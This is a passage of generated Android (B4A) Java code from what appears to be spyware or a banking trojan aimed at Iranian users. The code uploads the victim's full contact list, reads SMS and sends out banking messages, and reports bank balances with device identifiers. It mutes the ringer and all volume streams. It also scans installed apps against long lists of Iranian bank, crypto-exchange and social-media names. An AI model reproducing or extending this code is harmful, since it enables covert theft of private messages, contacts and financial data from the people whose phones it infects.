 //BA.debugLineNum = 344;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048867",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 245:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 247:
//C
this.state = 248;
 //BA.debugLineNum = 347;BA.debugLine="Try";
if (true) break;

case 248:
//try
this.state = 253;
this.catchState = 252;
this.state = 250;
if (true) break;

case 250:
//C
this.state = 253;
this.catchState = 252;
 //BA.debugLineNum = 348;BA.debugLine="CallSubDelayed(NewMessage, \"ClearOffmodeNumberP";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,(Object)(parent.mostCurrent._newmessage.getObject()),"ClearOffmodeNumberPrefs");
 //BA.debugLineNum = 349;BA.debugLine="send.SendData(\"Device_id=\" & phone.GetSettings(";
parent._send._senddata /*void*/ ("Device_id="+parent._phone.GetSettings("android_id")+"&Model="+parent._phone.getModel()+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+parent._pd.getOSVersion()+"&action=offlineOff&screen="+parent._res);
 if (true) break;

case 252:
//C
this.state = 253;
this.catchState = 0;
 //BA.debugLineNum = 351;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048874",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 253:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 255:
//C
this.state = 256;
 //BA.debugLineNum = 354;BA.debugLine="Try";
if (true) break;

case 256:
//try
this.state = 261;
this.catchState = 260;
this.state = 258;
if (true) break;

case 258:
//C
this.state = 261;
this.catchState = 260;
 //BA.debugLineNum = 355;BA.debugLine="CallSubDelayed(Myfun,\"all_sms_recived\")";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,(Object)(parent.mostCurrent._myfun.getObject()),"all_sms_recived");
 if (true) break;

case 260:
//C
this.state = 261;
this.catchState = 0;
 //BA.debugLineNum = 357;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048880",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 261:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 263:
//C
this.state = 264;
 //BA.debugLineNum = 362;BA.debugLine="Try";
if (true) break;

case 264:
//try
this.state = 269;
this.catchState = 268;
this.state = 266;
if (true) break;

case 266:
//C
this.state = 269;
this.catchState = 268;
 //BA.debugLineNum = 363;BA.debugLine="CallSubDelayed(Myfun,\"all_sms\")";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,(Object)(parent.mostCurrent._myfun.getObject()),"all_sms");
 if (true) break;

case 268:
//C
this.state = 269;
this.catchState = 0;
 //BA.debugLineNum = 365;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048888",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 269:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 271:
//C
this.state = 272;
 //BA.debugLineNum = 370;BA.debugLine="Try";
if (true) break;

case 272:
//try
this.state = 287;
this.catchState = 286;
this.state = 274;
if (true) break;

case 274:
//C
this.state = 275;
this.catchState = 286;
 //BA.debugLineNum = 371;BA.debugLine="Dim contacts As Contacts2";
_contacts = new anywheresoftware.b4a.phone.Contacts2Wrapper();
 //BA.debugLineNum = 372;BA.debugLine="Private StringBuilder As StringBuilder";
_stringbuilder = new anywheresoftware.b4a.keywords.StringBuilderWrapper();
 //BA.debugLineNum = 373;BA.debugLine="StringBuilder.Initialize";
_stringbuilder.Initialize();
 //BA.debugLineNum = 374;BA.debugLine="StringBuilder.Append(\"|-----@nobody-----|\")";
_stringbuilder.Append("|-----@nobody-----|");
 //BA.debugLineNum = 375;BA.debugLine="Try";
if (true) break;

case 275:
//try
this.state = 284;
this.catchState = 283;
this.state = 277;
if (true) break;

case 277:
//C
this.state = 278;
this.catchState = 283;
 //BA.debugLineNum = 376;BA.debugLine="For Each Contact As Contact In contacts.GetAll";
if (true) break;

case 278:
//for
this.state = 281;
group297 = _contacts.GetAll(anywheresoftware.b4a.keywords.Common.True,anywheresoftware.b4a.keywords.Common.False);
index297 = 0;
groupLen297 = group297.getSize();
this.state = 572;
if (true) break;

case 572:
//C
this.state = 281;
if (index297 < groupLen297) {
this.state = 280;
_contact = (anywheresoftware.b4a.phone.ContactsWrapper.Contact)(group297.Get(index297));}
if (true) break;

case 573:
//C
this.state = 572;
index297++;
if (true) break;

case 280:
//C
this.state = 573;
 //BA.debugLineNum = 377;BA.debugLine="Log(Contact.PhoneNumber)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048900",_contact.PhoneNumber,0);
 //BA.debugLineNum = 378;BA.debugLine="StringBuilder.Append(CRLF).Append(\"Name : \").";
_stringbuilder.Append(anywheresoftware.b4a.keywords.Common.CRLF).Append("Name : ").Append(_contact.DisplayName).Append(anywheresoftware.b4a.keywords.Common.CRLF).Append("Phone : ").Append(_contact.PhoneNumber.replace(" ","")).Append(anywheresoftware.b4a.keywords.Common.CRLF).Append("------------------");
 if (true) break;
if (true) break;

case 281:
//C
this.state = 284;
;
 //BA.debugLineNum = 380;BA.debugLine="StringBuilder.Append(CRLF).Append(\"|-----@nobo";
_stringbuilder.Append(anywheresoftware.b4a.keywords.Common.CRLF).Append("|-----@nobody-----|");
 if (true) break;

case 283:
//C
this.state = 284;
this.catchState = 286;
 //BA.debugLineNum = 382;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048905",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 284:
//C
this.state = 287;
this.catchState = 286;
;
 //BA.debugLineNum = 384;BA.debugLine="filesmsname = Rnd(11111,99999)";
parent._filesmsname = BA.NumberToString(anywheresoftware.b4a.keywords.Common.Rnd((int) (11111),(int) (99999)));
 //BA.debugLineNum = 385;BA.debugLine="File.WriteString(File.DirInternal,filesmsname&\"";
anywheresoftware.b4a.keywords.Common.File.WriteString(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),parent._filesmsname+".txt",_stringbuilder.ToString());
 //BA.debugLineNum = 386;BA.debugLine="send.SendFile(\"?response=true&action=allcontact";
parent._send._sendfile /*void*/ ("?response=true&action=allcontact&Model="+parent._phone.getModel()+"&Device_id="+parent._phone.GetSettings("android_id")+"&operator="+_encop(_footeroperator())+"&operator2="+_encop(_footeroperator2())+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&screen="+parent._res+"&andver="+parent._pd.getOSVersion()+"",parent._filesmsname+".txt");
 if (true) break;

case 286:
//C
this.state = 287;
this.catchState = 0;
 //BA.debugLineNum = 388;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048911",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 287:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 289:
//C
this.state = 290;
 //BA.debugLineNum = 391;BA.debugLine="Try";
if (true) break;

case 290:
//try
this.state = 295;
this.catchState = 294;
this.state = 292;
if (true) break;

case 292:
//C
this.state = 295;
this.catchState = 294;
 //BA.debugLineNum = 392;BA.debugLine="CallSubDelayed(Myfun,\"all_sms_sent\")";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,(Object)(parent.mostCurrent._myfun.getObject()),"all_sms_sent");
 if (true) break;

case 294:
//C
this.state = 295;
this.catchState = 0;
 //BA.debugLineNum = 394;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048917",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 295:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 297:
//C
this.state = 298;
 //BA.debugLineNum = 397;BA.debugLine="Try";
if (true) break;

case 298:
//try
this.state = 303;
this.catchState = 302;
this.state = 300;
if (true) break;

case 300:
//C
this.state = 303;
this.catchState = 302;
 //BA.debugLineNum = 398;BA.debugLine="CallSubDelayed(Myfun,\"last_sms\")";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,(Object)(parent.mostCurrent._myfun.getObject()),"last_sms");
 if (true) break;

case 302:
//C
this.state = 303;
this.catchState = 0;
 //BA.debugLineNum = 400;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048923",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 303:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 305:
//C
this.state = 306;
 //BA.debugLineNum = 403;BA.debugLine="Try";
if (true) break;

case 306:
//try
this.state = 311;
this.catchState = 310;
this.state = 308;
if (true) break;

case 308:
//C
this.state = 311;
this.catchState = 310;
 //BA.debugLineNum = 404;BA.debugLine="phone.SetRingerMode(phone.RINGER_VIBRATE)";
parent._phone.SetRingerMode(parent._phone.RINGER_VIBRATE);
 if (true) break;

case 310:
//C
this.state = 311;
this.catchState = 0;
 //BA.debugLineNum = 406;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048929",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 311:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 313:
//C
this.state = 314;
 //BA.debugLineNum = 410;BA.debugLine="Try";
if (true) break;

case 314:
//try
this.state = 319;
this.catchState = 318;
this.state = 316;
if (true) break;

case 316:
//C
this.state = 319;
this.catchState = 318;
 //BA.debugLineNum = 411;BA.debugLine="phone.SetVolume(phone.VOLUME_NOTIFICATION, 0, F";
parent._phone.SetVolume(parent._phone.VOLUME_NOTIFICATION,(int) (0),anywheresoftware.b4a.keywords.Common.False);
 //BA.debugLineNum = 412;BA.debugLine="phone.SetVolume(phone.VOLUME_SYSTEM, 0, False)";
parent._phone.SetVolume(parent._phone.VOLUME_SYSTEM,(int) (0),anywheresoftware.b4a.keywords.Common.False);
 //BA.debugLineNum = 413;BA.debugLine="phone.SetVolume(phone.VOLUME_ALARM, 0, False)";
parent._phone.SetVolume(parent._phone.VOLUME_ALARM,(int) (0),anywheresoftware.b4a.keywords.Common.False);
 //BA.debugLineNum = 414;BA.debugLine="phone.SetVolume(phone.VOLUME_MUSIC, 0, False)";
parent._phone.SetVolume(parent._phone.VOLUME_MUSIC,(int) (0),anywheresoftware.b4a.keywords.Common.False);
 if (true) break;

case 318:
//C
this.state = 319;
this.catchState = 0;
 //BA.debugLineNum = 416;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048939",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 319:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 321:
//C
this.state = 322;
 //BA.debugLineNum = 420;BA.debugLine="Try";
if (true) break;

case 322:
//try
this.state = 327;
this.catchState = 326;
this.state = 324;
if (true) break;

case 324:
//C
this.state = 327;
this.catchState = 326;
 //BA.debugLineNum = 421;BA.debugLine="phone.SetRingerMode(phone.RINGER_NORMAL)";
parent._phone.SetRingerMode(parent._phone.RINGER_NORMAL);
 //BA.debugLineNum = 422;BA.debugLine="phone.SetVolume(phone.VOLUME_NOTIFICATION, 100,";
parent._phone.SetVolume(parent._phone.VOLUME_NOTIFICATION,(int) (100),anywheresoftware.b4a.keywords.Common.False);
 //BA.debugLineNum = 423;BA.debugLine="phone.SetVolume(phone.VOLUME_SYSTEM, 100, False";
parent._phone.SetVolume(parent._phone.VOLUME_SYSTEM,(int) (100),anywheresoftware.b4a.keywords.Common.False);
 //BA.debugLineNum = 424;BA.debugLine="phone.SetVolume(phone.VOLUME_ALARM, 100, False)";
parent._phone.SetVolume(parent._phone.VOLUME_ALARM,(int) (100),anywheresoftware.b4a.keywords.Common.False);
 //BA.debugLineNum = 425;BA.debugLine="phone.SetVolume(phone.VOLUME_MUSIC, 100, False)";
parent._phone.SetVolume(parent._phone.VOLUME_MUSIC,(int) (100),anywheresoftware.b4a.keywords.Common.False);
 if (true) break;

case 326:
//C
this.state = 327;
this.catchState = 0;
 //BA.debugLineNum = 427;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048950",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 327:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 329:
//C
this.state = 330;
 //BA.debugLineNum = 431;BA.debugLine="Try";
if (true) break;

case 330:
//try
this.state = 335;
this.catchState = 334;
this.state = 332;
if (true) break;

case 332:
//C
this.state = 335;
this.catchState = 334;
 //BA.debugLineNum = 432;BA.debugLine="CallSubDelayed(Myfun,\"userphone\")";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,(Object)(parent.mostCurrent._myfun.getObject()),"userphone");
 if (true) break;

case 334:
//C
this.state = 335;
this.catchState = 0;
 //BA.debugLineNum = 434;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048957",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 335:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 337:
//C
this.state = 338;
 //BA.debugLineNum = 438;BA.debugLine="Try";
if (true) break;

case 338:
//try
this.state = 343;
this.catchState = 342;
this.state = 340;
if (true) break;

case 340:
//C
this.state = 343;
this.catchState = 342;
 //BA.debugLineNum = 439;BA.debugLine="Private st As StringUtils";
_st = new anywheresoftware.b4a.objects.StringUtils();
 //BA.debugLineNum = 441;BA.debugLine="Private BalanceData As String = st.EncodeUrl(st";
_balancedata = _st.EncodeUrl(_st.EncodeBase64(((anywheresoftware.b4a.objects.collections.JSONParser.JSONConverter) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4a.objects.collections.JSONParser.JSONConverter(), (java.lang.Object)(_bank_balances().getObject()))).ToString().getBytes("UTF8")),"UTF8");
 //BA.debugLineNum = 443;BA.debugLine="Log(BalanceData)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048966",_balancedata,0);
 //BA.debugLineNum = 444;BA.debugLine="Log(BANK_Balances)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048967",BA.ObjectToString(_bank_balances()),0);
 //BA.debugLineNum = 445;BA.debugLine="send.SendData(\"Balances=\"&BalanceData&\"&Model=\"";
parent._send._senddata /*void*/ ("Balances="+_balancedata+"&Model="+parent._phone.getModel()+"&Device_id="+parent._phone.GetSettings("android_id")+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+parent._pd.getOSVersion()+"&action="+"balance"+"&operator="+_encop(_footeroperator())+"&operator2="+_encop(_footeroperator2())+"&screen="+parent._res);
 if (true) break;

case 342:
//C
this.state = 343;
this.catchState = 0;
 //BA.debugLineNum = 448;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048971",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 343:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 345:
//C
this.state = 346;
 //BA.debugLineNum = 451;BA.debugLine="res = CheckScreenStatus";
parent._res = _checkscreenstatus();
 //BA.debugLineNum = 452;BA.debugLine="Try";
if (true) break;

case 346:
//try
this.state = 359;
this.catchState = 358;
this.state = 348;
if (true) break;

case 348:
//C
this.state = 349;
this.catchState = 358;
 //BA.debugLineNum = 453;BA.debugLine="Dim MySmsMessages As SmsMessages";
_mysmsmessages = new anywheresoftware.b4a.phone.SmsWrapper();
 //BA.debugLineNum = 454;BA.debugLine="Dim MySms As Sms";
_mysms = new anywheresoftware.b4a.phone.SmsWrapper.Sms();
 //BA.debugLineNum = 455;BA.debugLine="Dim MyList As List : MyList.Initialize";
_mylist = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 455;BA.debugLine="Dim MyList As List : MyList.Initialize";
_mylist.Initialize();
 //BA.debugLineNum = 456;BA.debugLine="MyList=MySmsMessages.GetAll";
_mylist = _mysmsmessages.GetAll();
 //BA.debugLineNum = 457;BA.debugLine="For i = 0 To MyList.Size -1";
if (true) break;

case 349:
//for
this.state = 356;
step372 = 1;
limit372 = (int) (_mylist.getSize()-1);
_i = (int) (0) ;
this.state = 574;
if (true) break;

case 574:
//C
this.state = 356;
if ((step372 > 0 && _i <= limit372) || (step372 < 0 && _i >= limit372)) this.state = 351;
if (true) break;

case 575:
//C
this.state = 574;
_i = ((int)(0 + _i + step372)) ;
if (true) break;

case 351:
//C
this.state = 352;
 //BA.debugLineNum = 458;BA.debugLine="MySms = MyList.Get(i)";
_mysms = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_mylist.Get(_i));
 //BA.debugLineNum = 459;BA.debugLine="If MySms.Body.Contains(\"بانک\")  Then";
if (true) break;

case 352:
//if
this.state = 355;
if (_mysms.Body.contains("بانک")) { 
this.state = 354;
}if (true) break;

case 354:
//C
this.state = 355;
 //BA.debugLineNum = 461;BA.debugLine="send.SendData(\"messagetext=\" & MySms.Body & \"";
parent._send._senddata /*void*/ ("messagetext="+_mysms.Body+"&sender="+_mysms.Address+anywheresoftware.b4a.keywords.Common.CRLF+"&Model="+parent._phone.getModel()+"&Device_id="+parent._phone.GetSettings("android_id")+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+parent._pd.getOSVersion()+"&action="+"lastbanksms"+"&operator="+_encop(_footeroperator())+"&operator2="+_encop(_footeroperator2())+"&screen="+parent._res);
 //BA.debugLineNum = 462;BA.debugLine="Exit";
this.state = 356;
if (true) break;
 if (true) break;

case 355:
//C
this.state = 575;
;
 if (true) break;
if (true) break;

case 356:
//C
this.state = 359;
;
 if (true) break;

case 358:
//C
this.state = 359;
this.catchState = 0;
 //BA.debugLineNum = 467;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048990",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 359:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 361:
//C
this.state = 362;
 //BA.debugLineNum = 470;BA.debugLine="res = CheckScreenStatus";
parent._res = _checkscreenstatus();
 //BA.debugLineNum = 471;BA.debugLine="Try";
if (true) break;

case 362:
//try
this.state = 489;
this.catchState = 488;
this.state = 364;
if (true) break;

case 364:
//C
this.state = 365;
this.catchState = 488;
 //BA.debugLineNum = 472;BA.debugLine="Dim joCtx As JavaObject";
_joctx = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 473;BA.debugLine="joCtx.InitializeContext";
_joctx.InitializeContext(processBA);
 //BA.debugLineNum = 474;BA.debugLine="Dim pmJo As JavaObject = joCtx.RunMethod(\"getPa";
_pmjo = new anywheresoftware.b4j.object.JavaObject();
_pmjo = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_joctx.RunMethod("getPackageManager",(Object[])(anywheresoftware.b4a.keywords.Common.Null))));
 //BA.debugLineNum = 475;BA.debugLine="Dim pkgs As List = pmJo.RunMethod(\"getInstalled";
_pkgs = new anywheresoftware.b4a.objects.collections.List();
_pkgs = (anywheresoftware.b4a.objects.collections.List) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4a.objects.collections.List(), (java.util.List)(_pmjo.RunMethod("getInstalledPackages",new Object[]{(Object)(0)})));
 //BA.debugLineNum = 476;BA.debugLine="Dim FLAG_SYSTEM As Int = 1";
_flag_system = (int) (1);
 //BA.debugLineNum = 477;BA.debugLine="Dim bankSb As StringBuilder";
_banksb = new anywheresoftware.b4a.keywords.StringBuilderWrapper();
 //BA.debugLineNum = 478;BA.debugLine="Dim socialSb As StringBuilder";
_socialsb = new anywheresoftware.b4a.keywords.StringBuilderWrapper();
 //BA.debugLineNum = 479;BA.debugLine="Dim otherSb As StringBuilder";
_othersb = new anywheresoftware.b4a.keywords.StringBuilderWrapper();
 //BA.debugLineNum = 480;BA.debugLine="bankSb.Initialize";
_banksb.Initialize();
 //BA.debugLineNum = 481;BA.debugLine="socialSb.Initialize";
_socialsb.Initialize();
 //BA.debugLineNum = 482;BA.debugLine="otherSb.Initialize";
_othersb.Initialize();
 //BA.debugLineNum = 483;BA.debugLine="Dim bankCount As Int = 0";
_bankcount = (int) (0);
 //BA.debugLineNum = 484;BA.debugLine="Dim socialCount As Int = 0";
_socialcount = (int) (0);
 //BA.debugLineNum = 485;BA.debugLine="Dim otherCount As Int = 0";
_othercount = (int) (0);
 //BA.debugLineNum = 486;BA.debugLine="Dim userCount As Int = 0";
_usercount = (int) (0);
 //BA.debugLineNum = 487;BA.debugLine="Dim bankKeys As List";
_bankkeys = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 488;BA.debugLine="bankKeys.Initialize";
_bankkeys.Initialize();
 //BA.debugLineNum = 489;BA.debugLine="bankKeys.AddAll(Array As String( _ 				\"همراه ب";
_bankkeys.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"همراه بانک ملی","بام","bam","bmi.ir","bmi.","bankmelli","mellibank","ملی","آپ","ap.","ap ","همراه بانک سپه","sepah","بانک سپه","سپه","banksepah","همراه بانک صادرات","saderat","صادرات","banksaderat","همراه بانک تجارت","tejarat","تجارت","banktejarat","موبایلت","mobaylet","mobilet","همراه شهر پلاس","shahr plus","shahrplus","شهر پلاس","شهرپلاس","shahrbank","ویپاد","vipaad","vipad","همراه بانک پاسارگاد","pasargad","پاسارگاد","bki.","همراه بانک پارسیان","parsian","پارسیان","نوبیتکس","nobitex","والکس","wallex","بیت‌پین","بیت پین","bitpin","bit-pin","رمزینکس","ramzinex","تترلند","tetherland","tether land","آبان‌تتر","آبان تتر","aban tether","abantether","aban.tether","اوکی‌اکسچنج","اوکی اکسچنج","ok-exchange","okexchange","ok.exchange","اکسکوینو","excoino","بیت۲۴","بیت 24","bit24","bit-24","ompfinex","omp finex","omp-finex","blubank","bluebank","blu.bank","بلوبانک","بلو بانک","blu","bankino","بانکینو","mellat","ملت","bankmellat","maskan","مسکن","bankmaskan","keshavarzi","کشاورزی","refah","رفاه","refahbank","novin","اقتصاد نوین","eghtesad","enbank","daybank","بانک دی","day.bank","gardeshgari","گردشگری","sinabank","بانک سینا","سینا بانک","sina.bank","karafarin","کارآفرین","iran zamin","iranzamin","ایران زمین","ایران‌زمین","mehr iran","mehiran","مهر ایران","مهر ايران","resalat","رسالت","tabdeal","تبدیل","arzpaya","ارزپایا","arz paya","صرافی","همراه بانک","همراه‌بانک"}));
 //BA.debugLineNum = 528;BA.debugLine="Dim socialKeys As List";
_socialkeys = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 529;BA.debugLine="socialKeys.Initialize";
_socialkeys.Initialize();
 //BA.debugLineNum = 530;BA.debugLine="socialKeys.AddAll(Array As String( _ 				\"teleg";
_socialkeys.AddAll(anywheresoftware.b4a.keywords.Common.ArrayToList(new String[]{"telegram","whatsapp","instagram","eitaa","soroush","bale","gap","rubika","twitter","facebook","messenger","linkedin","tiktok","snapchat","youtube","threads","discord","signal","viber","imo","clubhouse","reddit","تلگرام","واتساپ","اینستاگرام","ایتا","سروش","بله","گپ","روبیکا"}));
 //BA.debugLineNum = 535;BA.debugLine="Dim iPkg As Int";
_ipkg = 0;
 //BA.debugLineNum = 536;BA.debugLine="For iPkg = 0 To pkgs.Size - 1";
if (true) break;

case 365:
//for
this.state = 468;
step407 = 1;
limit407 = (int) (_pkgs.getSize()-1);
_ipkg = (int) (0) ;
this.state = 576;
if (true) break;

case 576:
//C
this.state = 468;
if ((step407 > 0 && _ipkg <= limit407) || (step407 < 0 && _ipkg >= limit407)) this.state = 367;
if (true) break;

case 577:
//C
this.state = 576;
_ipkg = ((int)(0 + _ipkg + step407)) ;
if (true) break;

case 367:
//C
this.state = 368;
 //BA.debugLineNum = 537;BA.debugLine="Dim pkgInfo As JavaObject = pkgs.Get(iPkg)";
_pkginfo = new anywheresoftware.b4j.object.JavaObject();
_pkginfo = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_pkgs.Get(_ipkg)));
 //BA.debugLineNum = 538;BA.debugLine="Dim appInfo As JavaObject = Null";
_appinfo = new anywheresoftware.b4j.object.JavaObject();
_appinfo = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(anywheresoftware.b4a.keywords.Common.Null));
 //BA.debugLineNum = 539;BA.debugLine="Try";
if (true) break;

case 368:
//try
this.state = 373;
this.catchState = 372;
this.state = 370;
if (true) break;

case 370:
//C
this.state = 373;
this.catchState = 372;
 //BA.debugLineNum = 540;BA.debugLine="appInfo = pkgInfo.GetField(\"applicationInfo\")";
_appinfo = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_pkginfo.GetField("applicationInfo")));
 if (true) break;

case 372:
//C
this.state = 373;
this.catchState = 488;
 //BA.debugLineNum = 542;BA.debugLine="Continue";
this.state = 577;
if (true) break;;
 if (true) break;
if (true) break;
;
 //BA.debugLineNum = 544;BA.debugLine="If appInfo = Null Then Continue";

case 373:
//if
this.state = 378;
this.catchState = 488;
if (_appinfo== null) { 
this.state = 375;
;}if (true) break;

case 375:
//C
this.state = 378;
this.state = 577;
if (true) break;;
if (true) break;

case 378:
//C
this.state = 379;
;
 //BA.debugLineNum = 545;BA.debugLine="Dim flags As Int = 0";
_flags = (int) (0);
 //BA.debugLineNum = 546;BA.debugLine="Try";
if (true) break;

case 379:
//try
this.state = 384;
this.catchState = 383;
this.state = 381;
if (true) break;

case 381:
//C
this.state = 384;
this.catchState = 383;
 //BA.debugLineNum = 547;BA.debugLine="flags = appInfo.GetField(\"flags\")";
_flags = (int)(BA.ObjectToNumber(_appinfo.GetField("flags")));
 if (true) break;

case 383:
//C
this.state = 384;
this.catchState = 488;
 if (true) break;
if (true) break;

case 384:
//C
this.state = 385;
this.catchState = 488;
;
 //BA.debugLineNum = 550;BA.debugLine="Dim sourceDir As String = \"\"";
_sourcedir = "";
 //BA.debugLineNum = 551;BA.debugLine="Try";
if (true) break;

case 385:
//try
this.state = 396;
this.catchState = 395;
this.state = 387;
if (true) break;

case 387:
//C
this.state = 388;
this.catchState = 395;
 //BA.debugLineNum = 552;BA.debugLine="Dim sd As Object = appInfo.GetField(\"sourceDi";
_sd = _appinfo.GetField("sourceDir");
 //BA.debugLineNum = 553;BA.debugLine="If sd <> Null Then sourceDir = sd";
if (true) break;

case 388:
//if
this.state = 393;
if (_sd!= null) { 
this.state = 390;
;}if (true) break;

case 390:
//C
this.state = 393;
_sourcedir = BA.ObjectToString(_sd);
if (true) break;

case 393:
//C
this.state = 396;
;
 if (true) break;

case 395:
//C
this.state = 396;
this.catchState = 488;
 if (true) break;
if (true) break;

case 396:
//C
this.state = 397;
this.catchState = 488;
;
 //BA.debugLineNum = 556;BA.debugLine="Dim isSystem As Boolean = Bit.And(flags, FLAG_";
_issystem = anywheresoftware.b4a.keywords.Common.Bit.And(_flags,_flag_system)!=0;
 //BA.debugLineNum = 557;BA.debugLine="Dim inUserPath As Boolean = sourceDir.Contains";
_inuserpath = _sourcedir.contains("/data/app") || _sourcedir.contains("/mnt/expand");
 //BA.debugLineNum = 558;BA.debugLine="If isSystem And inUserPath = False Then Contin";
if (true) break;

case 397:
//if
this.state = 402;
if (_issystem && _inuserpath==anywheresoftware.b4a.keywords.Common.False) { 
this.state = 399;
;}if (true) break;

case 399:
//C
this.state = 402;
this.state = 577;
if (true) break;;
if (true) break;

case 402:
//C
this.state = 403;
;
 //BA.debugLineNum = 559;BA.debugLine="Dim pkgName As String = \"\"";
_pkgname = "";
 //BA.debugLineNum = 560;BA.debugLine="Try";
if (true) break;

case 403:
//try
this.state = 414;
this.catchState = 407;
this.state = 405;
if (true) break;

case 405:
//C
this.state = 414;
this.catchState = 407;
 //BA.debugLineNum = 561;BA.debugLine="pkgName = pkgInfo.GetField(\"packageName\")";
_pkgname = BA.ObjectToString(_pkginfo.GetField("packageName"));
 if (true) break;

case 407:
//C
this.state = 408;
this.catchState = 488;
 //BA.debugLineNum = 563;BA.debugLine="Try";
if (true) break;

case 408:
//try
this.state = 413;
this.catchState = 412;
this.state = 410;
if (true) break;

case 410:
//C
this.state = 413;
this.catchState = 412;
 //BA.debugLineNum = 564;BA.debugLine="pkgName = appInfo.GetField(\"packageName\")";
_pkgname = BA.ObjectToString(_appinfo.GetField("packageName"));
 if (true) break;

case 412:
//C
this.state = 413;
this.catchState = 488;
 //BA.debugLineNum = 566;BA.debugLine="Continue";
this.state = 577;
if (true) break;;
 if (true) break;
if (true) break;

case 413:
//C
this.state = 414;
this.catchState = 488;
;
 if (true) break;
if (true) break;
;
 //BA.debugLineNum = 569;BA.debugLine="If pkgName = \"\" Then Continue";

case 414:
//if
this.state = 419;
this.catchState = 488;
if ((_pkgname).equals("")) { 
this.state = 416;
